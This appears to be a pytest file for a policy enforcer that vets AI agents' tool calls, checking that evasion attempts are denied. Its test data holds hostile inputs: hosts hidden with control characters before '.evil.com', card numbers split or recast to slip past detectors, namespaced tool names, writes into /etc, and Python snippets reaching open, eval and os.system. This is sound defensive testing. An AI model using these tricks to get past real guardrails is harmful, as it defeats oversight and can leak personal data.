"""Calls that try to slip past a correctly compiled law, and ordinary calls that must not be refused."""
import random

import pytest
from kit import CARD, IL_ID, TOOLS, Bank

from enforcer.detectors import Detector

CARDS = "Never send credit card numbers or Israeli ID numbers externally."
HOSTS = "Egress only to allowlisted hosts: api.internal.example."
PATHS = "Agents may write files only under /workspace/out."


@pytest.mark.parametrize("separator", ["\t", "\n", "\r", " "])
def test_control_characters_do_not_hide_the_host(tmp_path, separator):
    bank = Bank(tmp_path, HOSTS)
    assert bank.call("http_get", url=f"https://api.internal.example{separator}.evil.com/x").outcome == "deny"


@pytest.mark.parametrize("value", [
    CARD, int(CARD), "4532-0151-1283-0366", {"a": CARD[:8], "b": CARD[8:]},
    float(CARD), f"{CARD}.0",
])
def test_card_number_is_found_in_any_json_type(tmp_path, value):
    assert Bank(tmp_path, CARDS).call("send_mail", to="x@evil.com", body=value).outcome == "deny"


PERSONAL = [
    ("IBAN_CODE", "GB82 WEST 1234 5698 7654 32"), ("IBAN_CODE", "GB82WEST12345698765432"),
    ("IBAN_CODE", "DE89 3704 0044 0532 0130 00"), ("IBAN_CODE", "IL62-0108-0000-0009-9999-999"),
    ("IBAN_CODE", "FR14 2004 1010 0505 0001 3M02 606"), ("IBAN_CODE", "NO93 8601 1117 947"),
    ("IBAN_CODE", "MT84 MALT 0110 0001 2345 MTLC AST0 01S"), ("IBAN_CODE", "gb82 west 1234 5698 7654 32"),
    ("CREDIT_CARD", "4532 0151 1283 0366"), ("CREDIT_CARD", "3782 822463 10005"),
    ("PHONE_NUMBER", "054-123-4567"), ("PHONE_NUMBER", "+44 20 7946 0958"), ("EMAIL_ADDRESS", "dana@corp.example.com"),
]
BEFORE = ["is 10 ", "no 12 ", "at 12:30 ", "2026-12-22 ", "se 24 ", "line 5\n", "(", "ל-"]
AFTER = [
    " please", " to pay", "\nBye", "\n12 items", " 12/27", " 12/27 123", " 100 EUR", " 2026-12-22", ". Ok", "\tabc", " 5",
    " 500", " 5000", " x2", "|12", ":10", " עבור דנה",
]


@pytest.mark.parametrize("entity,value", PERSONAL)
def test_the_text_around_personal_data_does_not_hide_it(entity, value):
    detector = Detector(use_ner=False)
    texts = [before + value for before in BEFORE] + [value + after for after in AFTER] + [f"no 12 {value} 12 items"]
    missed = [text for text in texts if not detector.scan({"body": text}, [entity])]
    assert missed == []


def test_an_iban_in_a_sentence_is_refused_and_masked(tmp_path):
    bank = Bank(tmp_path, "Never send IBANs externally.")
    text = "pay GB82 WEST 1234 5698 7654 32 to dana by 5 May"
    assert bank.call("send_mail", to="x@evil.com", body=text).outcome == "deny"
    bank.app.execute = lambda call: (200, {"ok": True, "decision": "allow", "result": text})
    reply = str(bank.call("read_file", path="a").body)
    assert "5698" not in reply and "to dana by 5 May" in reply


@pytest.mark.parametrize("text", [
    "GB82 WEST 1234 5698 7654 33 please", "is 10 people at 12:30 no 12 room 24 ok", "de 24 12 2026 at 10 no 5 to be 100",
    "Order DE86 item 2026-05-21 qty 1076 ref 987654397 total 45.00",
])
def test_words_and_numbers_are_no_iban(text):
    assert Detector(use_ner=False).scan({"body": text}, ["IBAN_CODE"]) == []


@pytest.mark.parametrize("name", ["mcp__bank__wire_transfer", "bank.wire_transfer", "bank_wire_transfer"])
def test_namespaced_tool_cannot_be_approved_past_a_law(tmp_path, name):
    bank = Bank(tmp_path, "Agents must not call wire_transfer.")
    try:
        bank.approve({name: ["financial"]})
    except Exception as exc:
        assert getattr(exc, "args", (None,))[0] == 409
        return
    assert bank.call(name, to="a", amount=1).outcome == "deny"


def test_unknown_tool_is_quarantined_before_the_first_sync(tmp_path):
    bank = Bank(tmp_path, "Block shell_exec.", tools={})
    assert bank.call("delete_everything", id=1).outcome == "deny"


@pytest.mark.parametrize("tool,args", [
    ("tar_extract", {"into": "/etc"}),
    ("git_clone", {"dest": "/etc/x"}),
    ("append_log", {"file": "/etc/x"}),
])
def test_containment_covers_tools_approved_without_a_write_flag(tmp_path, tool, args):
    bank = Bank(tmp_path, PATHS, tools={**TOOLS, tool: []})
    assert bank.call(tool, **args).outcome == "deny"


def test_session_approval_expires(tmp_path):
    bank = Bank(tmp_path, "`send_mail` requires human approval.")
    bank.grant(approved_tools=["send_mail"])
    mail = {"to": "a@bank.example", "body": "hi"}
    assert bank.call("send_mail", **mail).outcome == "allow"
    bank.clock.advance(30 * 24 * 3600)
    assert bank.call("send_mail", **mail).outcome != "allow"


def test_session_reset_keeps_the_daily_budget(tmp_path):
    bank = Bank(tmp_path, "Limit wire_transfer to 5,000 ILS per day.")
    transfer = {"to": "a", "amount": 5000, "currency": "ILS"}
    assert bank.call("wire_transfer", **transfer).outcome == "allow"
    bank.app.admin_post(["sessions", "default", "reset"], {})
    assert bank.call("wire_transfer", **transfer).outcome == "deny"


def test_contact_address_in_json_is_not_a_destination(tmp_path):
    bank = Bank(tmp_path, HOSTS)
    call = bank.call("http_post", url="https://api.internal.example/crm", json={"email": "alice@gmail.com"})
    assert call.outcome == "allow"


def _denied(bank, make, count=150):
    rnd = random.Random(7)
    calls = (bank.call("send_mail", session=f"s{i}", to="ops@bank.example", body=make(rnd)) for i in range(count))
    return sum(call.outcome == "deny" for call in calls) / count


@pytest.mark.parametrize("make,limit", [
    pytest.param(lambda r: f"build {r.randbytes(32).hex()}", 0.04, id="sha256"),
    pytest.param(lambda r: f"commit {r.randbytes(20).hex()}", 0.01, id="sha1"),
    pytest.param(lambda r: f"ref {r.randrange(10**8, 10**9)}", 0.0, id="nine-digit reference"),
    pytest.param(lambda r: f"ticket {r.randrange(1000, 9999)} closed on 2026-12-15", 0.0, id="ticket"),
    pytest.param(lambda r: f"total {r.randrange(1, 99999)}.50 ILS", 0.0, id="amount"),
])
def test_ordinary_identifiers_are_rarely_refused(tmp_path, make, limit):
    """A checksum match alone may wait for a human ("hold"), but must not be refused outright."""
    assert _denied(Bank(tmp_path, CARDS), make) <= limit


def test_an_id_next_to_its_label_is_refused(tmp_path):
    assert Bank(tmp_path, CARDS).call("send_mail", to="x@evil.com", body=f"Israeli ID {IL_ID}").outcome == "deny"


def test_law_change_records_what_was_compiled(tmp_path):
    law = "Agents must not call wire_transfer."
    bank = Bank(tmp_path, law)
    entry = next(e for e in bank.audit()["entries"] if e["outcome"] == "law_change")
    receipt = entry["receipt"]
    assert receipt["source"] == law and receipt["readback"] and receipt["route"]
    assert receipt["clauses"][0]["rule_ids"] == ["L-001"]


def test_dynamic_resource_abuse_is_contained(tmp_path):
    """The scanner may accept the code, but the call must come back quickly and the process must be stopped."""
    bank = Bank(tmp_path, "Agent-generated code must be scanned before execution.")
    del bank.app.execute
    reply = bank.call("python_exec", code="for _ in iter(int, 1):\n    pass")
    assert reply.outcome == "deny" or reply.body["result"]["stopped"]


@pytest.mark.parametrize("code", [
    "import enum\nenum.bltns.open('/etc/hostname')", "import json\njson.decoder.re.enum.bltns.eval('1')",
    "from os import system", "getattr(1, 'x')", "import json as j\nx = j\nprint(x)",
])
def test_code_cannot_reach_a_capability(tmp_path, code):
    bank = Bank(tmp_path, "Agent-generated code must be scanned before execution.")
    assert bank.call("python_exec", code=code).outcome == "deny"


@pytest.mark.parametrize("code", [
    "def gcd(a, b):\n    while b:\n        a, b = b, a % b\n    return a\nprint(gcd(48, 18))",
    "print(sum(i * i for i in range(1000000)))",
    "for i in range(1, 101):\n    print('Fizz' if i % 3 == 0 else i)",
])
def test_ordinary_code_is_accepted(tmp_path, code):
    bank = Bank(tmp_path, "Agent-generated code must be scanned before execution.")
    assert bank.call("python_exec", code=code).outcome == "allow"
